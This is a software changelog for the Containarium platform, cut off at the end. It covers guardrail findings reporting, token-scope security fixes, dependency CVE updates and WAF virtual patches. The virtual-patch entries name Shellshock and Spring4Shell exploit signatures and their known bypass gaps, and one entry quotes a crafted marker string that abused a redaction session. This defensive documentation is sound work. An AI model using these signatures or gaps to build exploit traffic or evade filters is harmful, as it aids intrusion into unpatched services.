# Changelog

All notable changes to Containarium will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.0.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

## [0.156.0] - 2026-12-16


### Added

- **A run can now be told which server to report to** (#4363) (`StartBoxRunRequest.server_url`, capability `box_run_server_url`). The daemon exports it as `CONTAINARIUM_SERVER_URL` in the run's environment, so the guardrail hook and the run-end flush of a run as the unprivileged run user know where to send findings; until now only the box user's settings carried it. https, or http to a loopback address.

### Changed

- **A CI check keeps every Go version literal equal to the `go` directive in `go.mod`** (#4266). `scripts/ci/check-go-version-defaults.sh` compares the offline bundle and runner installer defaults, the bundle README's Go row, the `golang:` image bases, the workflow `go-version:` literals and the toolchain lock with `go.mod`, and runs in the workflow-lint lane with a self-test that seeds each kind of mismatch. The bundle README's override example now uses a `<version>` placeholder instead of a version below the default.

### Fixed

- **A flush that cannot remove the pending file after an "organization does not enforce" refusal now reports the rows it left** (#4348). `Kept` counts the rows still in `findings.sending` and the recorded error says so, instead of "kept 0".
- **The failed-command wrapper now reads the managed drop-in directory on macOS too** (#4367). A managed `Bash` ask rule or `allowManagedPermissionRulesOnly` in `/Library/Application Support/ClaudeCode/managed-settings.d/` is no longer missed, as `/etc/claude-code/managed-settings.d/` already was on Linux. `auto` mode stays unwrapped until checked live.

### Security

- **The pre-built Caddy release asset now embeds `golang.org/x/net` v0.64.0** (#3579). `make build-caddy` replaced x/net with v0.62.0, behind the v0.64.0 the container images moved to for GO-2026-7051/7052; it now uses the same version, and a test fails when the two pins differ. The release build still scans the asset with Trivy and fails on a fixed HIGH or CRITICAL finding.
- **The OpenTelemetry sidecar image builds with `golang.org/x/net` v0.64.0** (#4269). The builder manifest pinned v0.62.0, inside the affected range of GO-2026-7051 and GO-2026-7052; the pinned collector release still resolves an older x/net on its own, so the replace stays and moves to the fixed version.

## [0.155.0] - 2026-12-16

### Fixed

- **`containarium guardrail flush` no longer waits for the spool lock past its deadline, and `--wait` uses its whole budget** (#4352). The wait for the spool lock now ends when the flush's own context is done, instead of blocking until the lock frees.

### Changed

- **`containarium guardrail flush` reads the refusal by its code, not its wording** (#4305). The request it posts is now built from published protos (`proto/containarium/v1/guardrail_agent_traffic.proto`), with the same field and enum names as before. A `FailedPrecondition` answer is read as "this org is not enforcing" whatever its message says, and the rows are discarded; a control plane with no findings key answers `Unavailable` (503), and the rows are kept for a retry. A control plane older than that split, which answers a missing findings key with `FailedPrecondition`, now has its rows discarded instead of retried.

## [0.154.0] - 2026-12-15


### Added

- **`PARAMETER` guardrail kind (opt-in)** (#4349). A number that carries a
  customer's own logic in source code, such as a threshold, a rate or a limit,
  is now a guardrail kind of its own. The default policy and `guardrail redact`
  are unchanged; name it in a policy, or pass it to `guardrail scan --kind` and
  `guardrail verify --require-kind`. A redacted parameter is vaulted like PII. An
  engine must report it; one that cannot answers `FAILED_PRECONDITION`.

### Fixed

- **`guardrail flush` backs off after an org-not-enforcing refusal** (#4303).
  After the server says the org does not enforce Guardrails, no findings are
  sent for an hour (until the box's token or org changes), and every row
  discarded by the refusal is counted in the refused total, not only the
  current batch.
- **A secret left in a tool result reaches the findings list** (#4306).
  `guardrail flush` now sends a secret that stayed in a structured tool result
  as `UNREDACTED_AT_BATCH` instead of dropping it.
- **Findings recorded at the end of a run are sent with that run** (#4310). A
  daemon-started run now flushes the guardrail findings spool once when its
  command exits, before its token file is removed, waiting for a flush already
  running (`guardrail flush --wait`). Rows a failed flush leaves behind may still
  be sent later under another token; the limit is documented in
  `docs/architecture/guardrail.md`.
- **Toolchain downloads are retried** (#4343). Building the host toolchain tree
  now retries a pinned download on HTTP 429, a 5xx, a network error or a
  truncated response, up to five attempts with backoff (following `Retry-After`
  up to two minutes), and names the URL in every failure. One throttled
  download no longer fails a release build.

### Upgrading

- **Upgrade `containarium` before using a `PARAMETER` rule** (#4349). A policy
  that names `GUARDRAIL_KIND_PARAMETER` is read as JSON by the CLI, and a
  `containarium` from before this change fails on the unknown kind name. Binary
  gRPC clients are unaffected. Nothing changes for anyone who does not use the
  kind.

## [0.153.0] - 2026-12-15

### Added

- **`GetBoxHook` contract (#4335).** `GET /v1/containers/{username}/box-hook` is defined for reading which in-box `agent-box` a policed run would use.
- **`containarium code hook <box>` shows which `agent-box` a box would run (#4336).** It reports the version and sha256, or why there is none, for a box on any backend. `GetBoxHook` is now implemented and `GetSystemInfo` advertises `box_hook_info`.

### Fixed

- **A failed rollback in `AddCollaborator` is no longer silent** (#4244). When
  a later step of adding a collaborator failed and removing the account created
  by an earlier step also failed, the account was left behind with nothing
  logged. Each failed rollback is now logged with the account and the box, and
  is part of the returned error.
- **A data race on a peer's address is fixed** (#4272). Peer discovery could
  rewrite a known peer's address while another goroutine was building a request
  URL from it.
- **A guardrail finding the server refuses no longer stops a box's reporting** (#4299). `containarium guardrail flush` kept every row the server answered with an error, so one batch refused for good (an expired box token, an invalid request) was retried every minute while new findings filled the spool and were then dropped without notice. A batch the server refuses with a 4xx (other than 408, 425, 429 and the "organisation does not enforce" and "no findings key" answers, which are unchanged) is now moved to `findings.rejected` in the hook's state directory and the later batches are still sent; a network failure, 5xx, 408, 425 or 429 keeps the rows for the next flush as before. A row with a kind the proto does not define, or a type, tool name, session or agent id over 256 characters, fails validation in the box and goes to the same file instead of being sent. The quarantine file is bounded like the spool: when it is full, a refused batch stays for the next flush and an invalid row, which can never be sent, is dropped and counted rather than hold up the rows behind it; either way the flush fails. To send quarantined rows again, append `findings.rejected` to `findings.jsonl` and remove it. Each failed flush writes its error, with how many rows were sent, moved, kept and dropped, to `flush.error` in the state directory, which a clean flush removes.
- **A guardrail finding recorded while a flush was rotating the spool is no
  longer lost** (#4300). The hook's append to the findings spool and
  `containarium guardrail flush`'s rename-and-read of it now share a short
  lock in the state directory (`spool.lock`), released before the flush
  posts anything, so a row written at that moment is either sent or left in
  the fresh spool for the next flush.
- **Two guardrail flushes can no longer run at once** (#4302). `containarium
  guardrail flush` now holds its lock (`flush.lock` in the state directory)
  as an operating-system file lock instead of a lock file it replaced once it
  looked old, so a long flush can no longer be taken over by a second one,
  and a flush that crashed no longer leaves a lock that blocks the next one.

### Security

- **The command-policy staging path now trusts a file it keeps open, not one it re-opens by path.** A box is never less trusted because of this; it closes a narrow window where a stale re-check could be satisfied without the content it priced in actually being what gets used.

## [0.152.1] - 2026-12-13


### Fixed

- **An explicit `command_policy.unlisted_action` of `END_RUN` now ends the run at the first refused command** (#4297). Since #3801 both an unset action and `END_RUN` gave a run one retry before a refused command ended it, so a caller could not ask for "the first refused command ends the run, for a person to approve". Only an unset action (or a value this build does not know) keeps the one retry. `REFUSE_CONTINUE`, `ALLOW_RECORDED`, command-mode runs, hard denies and the engine-tool equivalents (#3873) are unchanged, and an older daemon reads `END_RUN` as before, so a caller can send it to any daemon that advertises `box_run_refuse_continue`.

## [0.152.0] - 2026-12-13


### Added

- **A box keeps the provisioning warnings from its create, and `containarium get` / `info` show them** (#4200). When a stack step fails without failing the create (#4171), the warning is now stored with the box and returned by `GetContainer` (and `ListContainers`) in the new `Container.provisioning_warnings` field, so whoever made an async create can read it once provisioning settles instead of finding it only in the daemon log. `containarium get <user>` and `containarium info <user>` print the warnings (`get --format json|yaml` carry them too), the MCP `get_container` tool returns them, and a remote `containarium create --wait` prints them again once the box is `RUNNING`. The stored list is bounded: at most 8 entries of at most 1024 bytes each; past 8, the last entry says how many more were left out (the daemon log has all of them). A new create starts with no warnings. A synchronous create still returns every warning in `CreateContainerResponse.warnings`, unchanged.
- **A box's guardrail findings now reach the server** (#4260). `containarium guardrail flush` posts the hook's findings spool to the server's findings endpoint with the box's own token (no new credential), keeping unsent rows when a send fails. `guardrail chat` flushes when it ends and the hook starts one background flush at most once a minute. Only findings the server can type are sent: coverage rows and a tool's input are counted and dropped, and a blocked prompt goes without its excerpt. A user who cannot read the box token sends nothing and the spool stays as it is.

## [0.151.3] - 2026-12-12


### Fixed

- **Daemon startup restarts a box's Docker at most once when it does not take the runtime** (#4135). A box whose Docker restarted successfully but still did not report the Containarium runtime was restarted again on every daemon start, stopping its containers each time. The restart is now recorded in the box's instance config (`user.containarium.docker_runtime_restart`) and not repeated for the same runtime version; the stamp is removed once Docker reports the runtime, and unsetting it allows one more restart. The `docker info` probe is now bounded (10 seconds in the box), boxes are upgraded four at a time so one unresponsive Docker no longer delays the rest, a box without Docker is skipped, a runtime script that lost its executable bit is repaired, and a failed `jq` install, `daemon.json` move or Docker restart is logged as a failure.
- **The Caddy binary shipped with a release is built with `github.com/klauspost/compress` v1.20.2** (#4285). The release build's vulnerability scan of that binary failed on CVE-2026-116591 (a denial of service through crafted zstd input, fixed in 1.20.2) because the Caddy build still pinned v1.18.7; v0.151.2 was tagged but never published for that reason. Hosts install this Caddy from the release, so they get the fixed library with v0.151.3. No configuration changes.

## [0.151.2] - 2026-12-12


### Fixed

- **An upgrade watchdog rollback also restarts the in-host WAF process** (#4153). Before, the watchdog restored the previous binary and restarted only the daemon, so a running `containarium-waf.service` kept executing the binary that had just been judged bad until its next restart. The watchdog now `try-restart`s the unit before the daemon; a masked, stopped or absent unit is left as it is, and a failure there is logged and never fails the rollback.
- **`containarium guardrail chat` always has a way out of the prompt** (#4203).
  Ctrl-C now ends the session even inside a bracketed paste whose end marker
  never arrives, SIGQUIT puts the terminal back out of raw mode before
  exiting, and a line ending in CR LF is one Enter instead of being refused
  as multi-line input.
- **The guardrail's idle-session sweep no longer removes a session that was replaced under it** (#4207). The sweep now removes a session only when the lock file it locked is still the one the session's path names, as a caller opening a session already checks. Before, a session ended and started again between the sweep's open and its lock, then back-dated past the idle cutoff, could be removed while a call held it, and its markers restarted numbering.
- **`guardrail redact --session` no longer gives a later value a marker quoted at the session's bound** (#4208). A literal `[TYPE#n]` quoted in a session is remembered only up to two bounds: numbers up to 1,000,000,000 and 4,096 distinct types per session. Before, a literal past a bound was forgotten, so a crafted text such as `see [EMAIL#1000000000] and [EMAIL#1000000001]` let the next new address be given `[EMAIL#1000000001]`. Now a session never issues a number above 1,000,000,000, and once a text has quoted more than 4,096 types it gives no new number to a value of a type whose literals it does not remember: the call is refused (`RESOURCE_EXHAUSTED`, exit 1, nothing returned, the session state unchanged) instead. Values already numbered keep their markers; a new session id numbers again. No ordinary conversation reaches either bound.
- **A core PostgreSQL or VictoriaMetrics container whose first-time setup failed is set up again on the next daemon start** (#4210). Before, the half-configured container was kept and every later start accepted it as healthy because it was running. A core container is now created with the instance config key `user.containarium.setup=pending`, which becomes `complete` only once setup succeeds. A start that finds `pending` runs setup again and reports the service ready only when it completes. Containers created by earlier releases have no key and are left as they are. PostgreSQL setup also now waits for the server to accept connections before it creates the role and database.
- **The slides-agent image's bundled Caddy is built with `golang.org/x/net` v0.64.0 and `github.com/klauspost/compress` v1.20.2** (#4234). The build pinned x/net v0.62.0, which is affected by GO-2026-7051 and GO-2026-7052 (fixed in v0.64.0), and the pinned Caddy release resolves klauspost/compress v1.20.1, affected by CVE-2026-116591 (fixed in v1.20.2). Both `--replace` pins now name the fixed versions.
- The offline bundle downloader and its README now default to the Go version `go.mod` pins (1.27.5) instead of 1.25.10. (#4235)
- **`containarium create --server` no longer fails with `context deadline exceeded` on a stack that provisions for longer than 15 minutes** (#4236). A remote create is now asynchronous over both HTTP and gRPC: the daemon answers `CREATING` as soon as it has accepted the request and provisions in the background, so no client deadline covers the provisioning. Without `--wait` the command returns at once and says the box is still provisioning and how to wait for it (`containarium get <user>`); with `--wait` it polls until the box is `RUNNING`, and `--wait-timeout` (default 5m) now applies to HTTP and gRPC creates alike. A wait that runs out reports the box as still provisioning, not as failed: the daemon finishes it regardless, and a client that disconnects mid-provisioning neither cancels nor deletes the box. An async create now also gets the steps the synchronous one always had (tenant secrets, the host-side SSH jump account and its keys). Because a remote create is now async, the CLI no longer prints its provisioning warnings (#4171), with or without `--wait`: they are in the daemon log. `--auto-restart-compose` now implies `--wait`, because its enable runs inside the box: if the box is still provisioning when the wait runs out, the command exits non-zero, says the flag was not applied, and prints the `containarium compose enable` command to run once the box is `RUNNING`.
- **`containarium guardrail chat` draws its `> ` prompt and switches bracketed paste on and off on the terminal, not on stderr** (#4237). They go to the terminal device the editor echoes to. Before, redirecting stderr (`2> file`) hid the prompt and left paste mode off, so a multi-line paste arrived unmarked and was refused. With no writable terminal they are skipped.
- **`containarium guardrail chat` handles three terminal edge cases** (#4238). A Ctrl-C that arrives in input discarded after an Enter (more lines in the same read, or while a multi-line paste is being drained) now ends the session instead of being lost. The LF of a CR LF Enter that arrives after the 40ms grace is absorbed as that Enter's continuation at the next prompt, rather than opening it as an empty Enter and getting what follows refused as multi-line. A signal (SIGINT, SIGTERM, SIGHUP, SIGQUIT) that arrives during a turn restores the terminal, and the prompt loop can no longer put it back in raw mode before the process exits.

### Security

- **Calls from a daemon to a sentinel-discovered peer no longer trust the public root certificates when `CONTAINARIUM_SENTINEL_CA_FILE` is set but unusable** (#4150). With that file missing, unparsable or holding no certificate, those HTTPS calls now verify the sentinel by name against the pool CA, or fail closed when there is none, as the terminal dial already did. Without the file set, nothing changes.

## [0.151.1] - 2026-12-11


### Fixed

- **A stack's post-install steps now run after the box's user is created** (#4219). `containarium create <user> --stack <id>` ran the stack's post-install steps (and, for the `docker` and `gpu-docker` stacks, the docker group membership) as that user before the user existed, so they always failed with `su: user ... does not exist` and never took effect: no `ANDROID_HOME`, VNC password or default AVD for `android-studio`, and the user was never added to the `docker` group. They now run right after the user is created, so a stack whose steps succeed ends with no provisioning warning, and a step that fails is reported with its own exit status and output. Boxes created before this fix keep what they have; re-run the steps by hand or re-create the box. The failures had been logged only until #4197 returned them as warnings.

## [0.151.0] - 2026-12-11


### Security

- **Go toolchain 1.27.5** (#4211; GO-2026-7037, 7038, 7039, 7049, 7051, 7052). `go.mod`, every CI workflow, the image builds and the box toolchain lock moved from 1.27.4; `golang.org/x/net` moved to v0.64.0 (and `golang.org/x/crypto` to v0.60.0 with it). The `govulncheck` gate was failing on the standard library and `x/net` advisories. No code change.

### Added

- **`guardrail redact --session <id>` keeps placeholder numbers across calls**
  (#4180). Within one session the same personal-data value gets the same
  placeholder (`[EMAIL#1]`) in every call, and a new value gets the next
  number, never one a placeholder already quoted in the session uses. Only personal data is redacted in a session; secrets are always
  refused. The session keeps a random key and keyed digests of the values,
  never a value, 0600 in the user's own state directory (`--state-dir`,
  default the hook's), and removes them after 24 hours unused. A digest
  beside its key can be brute-forced for a short value such as a name. Without
  `--session` nothing changes and nothing is kept.
- **`containarium guardrail chat` redacts each prompt before your own `claude -p` sees it** (#4182). Personal data becomes a stable marker such as `[EMAIL#1]` for the whole session, a prompt holding a secret is refused whole (exit status 3), and an engine or scan failure sends nothing (exit status 1). A paste is one prompt; multi-line input without bracketed paste is refused. The prompt goes to claude on stdin and is never written to disk. Findings are recorded in the guardrail hook's spool. `SessionHeld` with an empty state directory now reports held, as its fail-closed contract says.
- **The guardrail hook refuses a file write holding a session's marker**
  (#4186). When prompts are redacted with `guardrail redact --session`, an
  `Edit`, `Write` or `NotebookEdit` whose new content holds a marker that
  session issued (`[EMAIL#1]`) is denied, because the file would get the
  marker instead of the value. Text that only looks like a marker, such as
  `[PR#12]`, is written as before. If the session's marker table cannot be
  read, only a file write containing a marker-shaped token is denied, and
  the denial says why. Shell commands and MCP tools are not checked.

### Changed

- **A prompt the coding-agent hook blocks now says why it cannot be redacted** (#4181). A prompt typed to the agent is always blocked when it contains a finding, personal data included, because a hook cannot rewrite a prompt; the block reason now says so and points to `containarium guardrail chat`, which redacts personal data before the prompt reaches the agent. The findings spool gains an event value, `GUARDRAIL_HOOK_EVENT_WRAPPER`, for rows that wrapper writes; existing values are unchanged.

### Fixed

- **A command the daemon runs inside a box now fails when it exits non-zero** (#4162). The daemon's in-box command runner reported only whether a command could be started, so a command that ran and failed counted as a success. It now returns the exit status as an error. Steps that must succeed, such as setting a Windows VM's Administrator password, creating the box user and installing its SSH keys, now fail instead of reporting success. Checks that test for something in a box, such as whether docker or podman is installed, now get the right answer: a `test -x` that exited 1 used to read as "installed". Best-effort steps, such as a stack's post-install commands and removing a staged backup dump, still do not fail the operation, but their failures are now logged.
- **The `android-studio` stack downloads a current IDE, and a failed stack step is now visible** (#4171). The stack pointed at an archive URL that answers 404, so a box created with it had no Android Studio. It now downloads the current stable release and verifies its sha256 before extracting. A stack pre- or post-install step that fails still does not fail the create, but `CreateContainerResponse` gains a repeated `warnings` field naming each failed step, and `containarium create` prints them. Warnings are reported on a synchronous create; an async create logs them on the daemon.
- **A box stopped on purpose is no longer started again when its host VM boots** (#4178). The spot-VM startup script (`startup-spot.sh`, both Terraform copies) started every stopped container it found after a reboot or preemption, ignoring `boot.autostart`. It now follows what Incus does: a box with `boot.autostart=true` is started; one with it unset is started only if it was running before; one with `false` (including a box held with `containarium stop --hold`) stays stopped. Boxes the daemon creates have `boot.autostart=true`, so running boxes still come back after a preemption. A stopped box that still has `boot.autostart=true` is still started. The change reaches a host through its startup script.
- **Core-service setup no longer reports a failed database or user creation as "might already exist"** (#4193). Creating the platform Postgres user and database, and the Grafana database, now checks whether the object exists first, skips it when it does, and fails setup on any other error. Best-effort steps in core-service setup (base-script commands, the collector reload) are now logged when they fail.
- **Collaborator removal no longer fails for an account that is already gone, and stopping an app no longer fails for a container that is already gone** (#4194). Now that a command run inside a box reports a non-zero exit, `userdel` on a missing account (exit 6) counts as removed and `podman stop` runs with `--ignore`. Other failures of app start, stop, restart and deploy, and of collaborator account creation, are returned as errors. Failures of the best-effort steps in collaborator setup and removal (runtime group membership, sudoers file removal) are now logged.
- **Installing a stack, and delivering secrets to a box, now act on the exit status of their must-succeed steps** (#4195). Installing a stack into a running box checks that the user exists by running `id`: a non-zero exit still falls back to the `ubuntu` user, but a failure to run the check at all is now returned instead of silently switching users. A failed package index update or package install already failed the install and still does. A failed dev-stack post-install step still does not fail the install, but is now logged instead of discarded. When `/run/secrets` cannot be prepared in a box, even in root-only mode, a secrets refresh now returns the error instead of reporting success with the file-mode secrets silently skipped.

## [0.150.2] - 2026-12-10


### Fixed

- **A run's prompt is no longer limited to about 128 KiB** (#4169). The
  prompt of an engine run (`StartBoxRun`, `containarium code run`, the MCP
  `code_run` tool) was quoted onto the engine's command line, and that
  command is spawned as a single argument, which Linux caps at 128 KiB: a
  larger prompt failed at start with "argument list too long". The prompt
  is now written to a file only the run's user can read (mode 0600) and the
  engine reads it on stdin (`claude -p`, `codex exec -`, `pi -p`); the file
  is removed as soon as the run has opened it, or by the start when the
  start fails. The engine receives the same prompt text as before, so
  prompt hooks see it unchanged. A run's record and `process_list` no
  longer show the prompt: the recorded command ends at the engine's flags.

## [0.150.1] - 2026-12-09


### Fixed

- **A box whose package install fails is no longer reported as created**
  (#4160). Box provisioning now checks the exit status of its package and
  service steps, so a create that used to succeed while leaving the box
  without podman, `tmux` or `mosh` now fails with the package manager's own
  message. Podman on Ubuntu and Debian boxes now comes from the
  distribution's repositories instead of the third-party
  `devel:kubic:libcontainers:unstable` repository, whose inconsistent mirrors
  triggered the problem. Existing boxes are not changed.

### Security

- **A run token with no granted scopes now grants nothing**
  (GHSA-2639-qjr9-x5vr). When a skill run was granted none of the skill's
  scopes, its token was issued without a scope list, which was read as
  unrestricted. Such a token now carries the scope `none`, and a run token
  without a scope list is refused. A run that relied on the old behaviour
  will now get `PermissionDenied`: start it with a token that holds the
  scopes the skill declares.
- **Sending a task to an agent box is limited to the run it belongs to**
  (GHSA-2639-qjr9-x5vr). `call_agent` / `SendAgentTask` was gated on the
  `agents:call` scope alone. It now requires the admin role, except for the
  daemon's own crew hops and for an agent calling a member of its own crew run
  that its skill lists in `allowed_peers`. Non-admin users who called agents
  directly will get `PermissionDenied`. Starting a second crew run with the id
  of one still in progress is now refused.
  A single-skill run can no longer call its `allowed_peers`; only members of a
  crew run can.
- **Host-wide information now needs the admin role** (GHSA-2639-qjr9-x5vr).
  Any valid token could read the whole event stream, the Grafana, Alertmanager
  and Guacamole proxies and the core-services list; `security:read` could read
  any container's process and file policy. Now:
  `/v1/events/subscribe` sends a non-admin only events for its own containers,
  apps and findings, and refuses run tokens; the proxies, core-services, sentry
  status, the bad-destination and miner-signature lists and the default
  policies are admin-only; a container's policy is readable by its owner or an
  admin.
  In the web UI, non-admin users lose the monitoring dashboard and the
  core-services list.
  The Remote Desktop button also returns 403 for them, and non-admins no
  longer receive route events.
- **The agent task queue is no longer open to any `agents:run` token**
  (GHSA-2639-qjr9-x5vr). Enqueuing a task and starting a worker now need the
  admin role; leasing and completing need an admin or the skill's own worker
  credential, which sees only that skill's tasks. The worker credential's
  identity is no longer taken from `worker_id`, and lease tokens are random.
  Restart running workers after upgrading.

## [0.150.0] - 2026-12-09


### Added

- **`logs:read`, a token scope that only reads box logs.** `containarium logs`,
  the MCP `box_logs` tool and `TailBoxLogs` now accept `logs:read` or
  `ssh:write`, so a monitoring agent no longer needs a scope that can also
  change a box's SSH keys, start runs and write files. Existing `ssh:write`
  tokens keep working, and the owner / collaborator / admin rule is unchanged.
  `logs:read` does not cover the code-run reads. A token that delegates it must
  carry it too. See `docs/BOX-LOGS.md`.
- **MCP tool annotations.** `tools/list` from the platform MCP server and from
  agent-box now carries `readOnlyHint`, `destructiveHint`, `idempotentHint` and
  `openWorldHint` for every tool, so a client can offer a read-only mode.
  agent-box previously advertised every tool, `read_file` included, as
  destructive. The hints are not a security control: token scopes still decide
  what a call may do. `get_secret` is deliberately not marked read-only.

### Changed

- **Installs and upgrades now set up the in-host WAF service** (#4100).
  `containariumd service install`, `pool join`, and the daemon each time it
  starts from its installed systemd unit write `containarium-waf.service`,
  enable it, and (re)start it if it is not running the current binary. That
  covers upgrades that only swap the binary. Every such host therefore runs the
  process and listens on TCP port 15001, though it inspects nothing until a
  tenant lists an intra-tenant WAF port. A restart resets the connections it is
  inspecting. A WAF failure is logged and never fails an install or upgrade.
  Mask the unit to keep it off a host (one that was only disabled is enabled
  again); see
  [the runbook](docs/security/INHOST-WAF-RUNBOOK.md#turn-it-off). Because the
  service holds `containariumd` open, replace that file by renaming over it
  (`install` or `mv`), not with `cp`.

### Fixed

- A terminal opened on a box that lives on a sentinel-discovered backend now
  verifies the sentinel's certificate by its name when the sentinel is
  addressed by a bare IP, as the daemon's other calls through the sentinel
  already do, instead of failing the TLS handshake. It never falls back to
  the public roots when the sentinel CA file is set but cannot be used
  (#4102).
- Documented: calls from a daemon to sentinel-discovered peers are not
  supported yet. The sentinel's `/peer/` proxy accepts only the admin
  secret, so they are refused with 401. The daemon now says so once at
  startup. Support through per-backend mTLS is planned in #4142 (#4102).

### Security

- **The exceptions for the `tar` bundled inside the managed npm are renewed
  until 2027-03-31** (#3887). No npm release carries a fix yet. The renewal
  adds two memory-exhaustion advisories (CVE-2026-140118, CVE-2026-140119).
  `docs/MANAGED-TOOLCHAINS.md` says where this npm runs and what an exploit
  could reach; removing the exceptions is tracked in #4139.
- **File policy reports listed files the kernel may not match** (#4055). When
  the file system reports a device for a file other than its mount's (for
  example an overlay whose layers span file systems), the kernel's
  `(device, inode)` key may not match the file. A deny entry there may not be
  refused, and an admitted program is refused. The daemon now checks each
  file against the box's `mountinfo` when keying and logs such paths as not
  enforceable. Paths whose mount device cannot be established are logged as
  identity unknown. Keys are unchanged in both cases, and the exec allow list
  stays armed and fails closed.
- **A daemon stop or restart no longer opens a fail-closed tenant's in-host WAF
  ports** (#4099). While any box-to-box port is steered to the in-host WAF, the
  daemon's network programs stay attached when it stops, is killed or restarts,
  and the next daemon replaces them in place. A `block` + `closed` tenant's
  listed ports stay inspected, or refused while the WAF process is down. On
  such a host, network policies, egress allow-lists and virtual patches are
  enforced as they were at the stop until the daemon is back and has taken
  over. A host that steers nothing behaves as before. The first restart after
  upgrading from an earlier release still detaches once. **Before going back to
  an earlier release by hand, stop the daemon and remove
  `/sys/fs/bpf/containarium/netpolicy`**; `scripts/deploy-binary.sh` does so
  when it rolls back. Needs bpffs at `/sys/fs/bpf`. See
  [the Tier 3 guide](docs/security/VIRTUAL-PATCHING-TIER3.md#in-host-steering).
- **The daemon no longer fetches its peer certificate over plain `http://` from
  a sentinel on another host** (#4101). The response carries the daemon's
  private key. A loopback sentinel URL still works, the bootstrap follows no
  redirects, and an explicit, logged opt-in restores the old behaviour. See
  "Upgrading".

### Upgrading

- **Breaking: a daemon with an `http://` sentinel URL on another host no longer
  gets a peer certificate** (#4101). This corrects what the 0.148.0 upgrade note
  for #4051 implied, that such a URL was enough and only an `https://` one also
  needed `CONTAINARIUM_SENTINEL_CA_FILE`. Before upgrading a daemon, set
  `CONTAINARIUM_SENTINEL_URL` (or `--sentinel-url`) to
  `https://<sentinel>:8889` and `CONTAINARIUM_SENTINEL_CA_FILE` to the
  sentinel's CA certificate (`containarium pki ca-cert --key <ca.key>` prints
  it), or accept the private key crossing the network in clear with
  `CONTAINARIUM_INSECURE_PEER_PKI_BOOTSTRAP=1`
  (`--insecure-peer-pki-bootstrap`). A daemon with neither still starts, unless
  `--require-peer-mtls` is set, and logs the refusal once: it has no peer
  certificate, peer calls fall back to plain HTTP, and a sentinel calling it
  over TLS (the default) stops syncing certificates and SSH keys. Loopback
  sentinel URLs are not affected.

### Documentation

- The ingress WAF overhead page now has measured numbers for each way to stop
  large inspected bodies on one tenant's routes from slowing every route: an
  RE2 regex backend, a concurrency cap, rate limits, a separate ingress
  process, more CPU and a lower inspection limit, with a recommendation
  (#4089). Nothing changed in how the ingress behaves.

## [0.149.0] - 2026-12-08


### Added

- **Virtual patches from a scan finding** (#4112, part of #4105). An admin can
  block the exploit of one CVE on one route hostname at the ingress proxy while
  the box is upgraded: `containarium waf patch add --finding <id> --host <host>`,
  then `list`, `get` and `rm`. Rules come from a catalog reviewed in this
  repository. It starts with CVE-2021-44228 (Log4Shell), and a CVE with no entry
  is refused with "no virtual patch available". Every patch expires (14 days by
  default, 90 at most). It runs ahead of the tenant's WAF policy and blocks
  even when that policy is off or detect. On a host whose enforce switch is off
  it only records matches and reports `DETECTING`. It needs a host started with
  `CONTAINARIUM_WAF_INGRESS=1` and the Caddy release asset, and it covers only
  HTTP (not gRPC) requests through the ingress proxy. A virtual patch matches
  common forms of the exploit only: a determined attacker can get past it, and
  it is not a substitute for upgrading. Known gaps include compressed bodies,
  base64 the application decodes, XML markup inside the token and values
  encoded more times than the rule decodes; `get` prints the scope and these
  examples.
- **Virtual patch lifecycle in the audit log and metrics** (#4113, part of
  #4105). The daemon now ends an expired virtual patch as `EXPIRED` and writes
  the audit entries `virtual_patch.created`, `.expiring` (72 hours before
  expiry), `.expired`, `.removed` (by `rm` or by a replacing `add`) and
  `.not_applied`, each once per patch, also across restarts and with several
  daemons on one database. The gauge
  `containarium_virtual_patch_expiry_seconds` reports the seconds left for
  each active patch, so an alert can fire before one expires. Expiry itself
  still takes effect at the route sync, whether or not this has run. A patch
  is bound to its hostname: deleting the route (as a box move or recreate
  does) does not end it; it reads `NOT_APPLIED` while the hostname has no
  route and is applied again when the hostname is routed again.
- **MCP tools for virtual patches** (#4114, part of #4105). The platform MCP
  server has `create_virtual_patch`, `list_virtual_patches`,
  `get_virtual_patch` and `remove_virtual_patch`. They use the same client,
  defaults and refusals as `containarium waf patch`, and print what a patch
  does not cover. They need the admin role and the network-policy read or write
  scope.
- **Virtual patches end early once package scans confirm the fix** (#4115,
  part of #4105). A patch made from a trivy finding is ended as `RELEASED`
  and audited `virtual_patch.released` once the container's two newest
  pentest scans both ran trivy successfully on their first attempt after the
  patch was added, one after the other and on the daemon that hosts the box,
  and no longer report the CVE, and the route still points at that
  container. Anything less keeps the patch until it expires: a failed,
  skipped, queued, retried or overlapping scan, a scan picked up by another
  daemon on a shared database, a finding from OpenVAS, Nuclei or a web scan,
  a missing or repointed route, a recreated box, pruned scan history, or a
  patch added with `--keep-until-expiry`. A finding's `resolved` status is
  not used. Pentest scan jobs now record which daemon enqueued and ran them.
- **Virtual patches for Shellshock and Spring4Shell** (#4116, part of #4105).
  `containarium waf patch add` now accepts findings for CVE-2014-6271
  (Shellshock) and CVE-2022-22965 (Spring4Shell), next to CVE-2021-44228. The
  Shellshock patch refuses a request header, cookie, parameter or body value
  that starts with `() {`; the Spring4Shell patch refuses a query, form or
  multipart parameter name whose path goes through `class.`. Each matches
  common forms of the exploit only and is not a substitute for upgrading Bash
  or Spring Framework. `get` prints, per CVE, what the rule also refuses on
  purpose and its known gaps, such as base64-encoded values for Shellshock and
  EBCDIC form bodies or base64 encoded-word multipart names for Spring4Shell.
  A finding that names two CVEs with a patch is still refused: one patch
  covers one CVE.

### Fixed

- A daemon start no longer restarts Docker or runs a package manager inside
  boxes that are already configured, so containers running there are left
  alone. Docker is restarted only when its running daemon does not have the
  Containarium runtime as configured, including after an earlier restart that
  failed (#4068).
- **A failed security scan no longer marks findings resolved** (#4109). A
  finding is resolved only when a later run scans the same target with the
  module that reports it. A scan job in which a module failed is now recorded
  as failed (and retried), including when `trivy` or `nuclei` exits with an
  error and no output. Findings of stopped, unreachable or no longer opted-in
  targets stay open.

### Security

- **`guardrail scan` and `guardrail apply` accept only a local detection
  engine** (#3996). `--engine` must be a unix socket path, `unix://<path>`
  or a loopback `host:port`, the rule `guardrail hook` and `guardrail redact`
  already apply: the connection is not encrypted and carries the text being
  scanned. Anything else, including a remote host, `0.0.0.0`, `:<port>` and
  `dns:///` forms, is now refused before anything is sent. A bare socket path
  now works with these two commands. `scan`, `apply`, `redact` and `hook`
  no longer use a proxy to reach the engine: with `HTTPS_PROXY` set, an
  address with a mistyped port was sent to the proxy.
- **A very large virtual-patch lifetime is refused instead of wrapping around**
  (#4126). `containarium waf patch add --expires` and the `create_virtual_patch`
